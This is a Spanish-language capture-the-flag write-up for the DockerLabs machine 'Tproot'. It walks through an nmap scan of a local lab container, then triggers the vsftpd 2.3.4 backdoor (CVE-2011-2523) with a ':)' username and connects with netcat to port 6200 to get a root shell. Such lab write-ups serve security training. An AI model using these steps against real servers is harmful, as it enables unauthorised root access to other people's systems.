# DockerLabs - Máquina Tproot (Muy Fácil)

**Plataforma:** DockerLabs \
**Dificultad:** Muy Fácil \
**Fecha:** 2026-09-16 \
**Autor:** ghostface

---

## Resumen

Tproot es una máquina Linux de nivel "Muy Fácil" que expone los servicios FTP y HTTP.
El servicio FTP ejecuta **vsftpd 2.3.4**, una versión conocida por contener una puerta trasera
(CVE-2011-2523) que permite ejecución remota de comandos. Aprovechando esta vulnerabilidad
mediante Metasploit, se obtiene directamente una shell como **root**.

**Conceptos trabajados:**

- Escaneo de puertos (Nmap)
- Identificación de versiones de servicios
- Búsqueda de exploits públicos (Searchsploit)
- Explotación con Metasploit (vsftpd 2.3.4 Backdoor)

## 1. Desplegamos la máquina

```
sudo bash auto_deploy.sh tproot.tar
```

![Despliegue de la máquina vulnerable](images/01-Despliegue.png)

## 2. Reconocimiento

### Verificación de la conectividad con la máquina

```
ping -c 4 172.17.0.2
```

![Verificación de conectividad](images/02-Verificar-conectividad.png)

Como el TTL = 64, confirmamos que la máquina objetivo es una máquina Linux.

### Escaneo de puertos

```
nmap -p- -sC -sV 172.17.0.2
```

- -p-: Escanea todos los puertos.
- -sC: Ejecuta los scripts NSE (Nmap Scripting Engine) por defecto para obtener información adicional de los servicios.
- -sV: Sondear puertos abiertos, para obtener información de servicio/versión.
  ![Escaneo de puertos](images/03-Escaneo-de-puertos.png)

#### Servicios expuestos

```
PORT      STATE    SERVICE    VERSION
21/tcp    open     ftp        vsftpd 2.3.4
80/tcp    open     http       Apache httpd 2.4.58 ((Ubuntu))
```

## 3. Análisis de vulnerabilidad

### Observación

La descripción de la máquina nos proporciona una pista de que es lo que se debe hacer.
![Descripción](images/04-Descripción-máquina.png)

### Confirmación de vulnerabilidad

La versión 2.3.4 de vsftpd contiene una puerta trasera (backdoor) conocida, correspondiente a **CVE-2011-2523**. Cuando un atacante proporciona un nombre de usuario que contiene `:)` durante el proceso de autenticación, el servicio activará una shell oculta en el puerto **6200/tcp**, y dicha shell se ejecuta directamente con privilegios de **root**.

- Broadcom. _Detalles de la firma de ataque: CVE-2011-2523_.
  https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33416
- _Detalles de la vulnerabilidad: CVE-2011-2523_.
  https://nvd.nist.gov/vuln/detail/cve-2011-2523

## 4. Explotación de la vulnerabilidad

### Activar la puerta trasera (Backdoor)

Se debe usar un nombre de usuario que contenga los caracteres **‘:)’** y en el **password** se puede poner cualquier cosa.

```
ftp 172.17.0.2
```

![Activar Backdoor](images/05-Activar-backdoor.png)

### Conectarse al puerto 6200 desde otra terminal

- nc: Netcat, herramienta de red que lee y escribe datos a través de conexiones TCP/UDP

```
nc 172.17.0.2 6200
```

![Conectarse al puerto 6200](images/06-Conectarse-al-pueto-6200.png)

### Verificamos el nombre de usuario

```
whoami
```

![Verificamos Usuario](images/07-Veficamos-usuario.png)

y como podemos observar ya somos root.
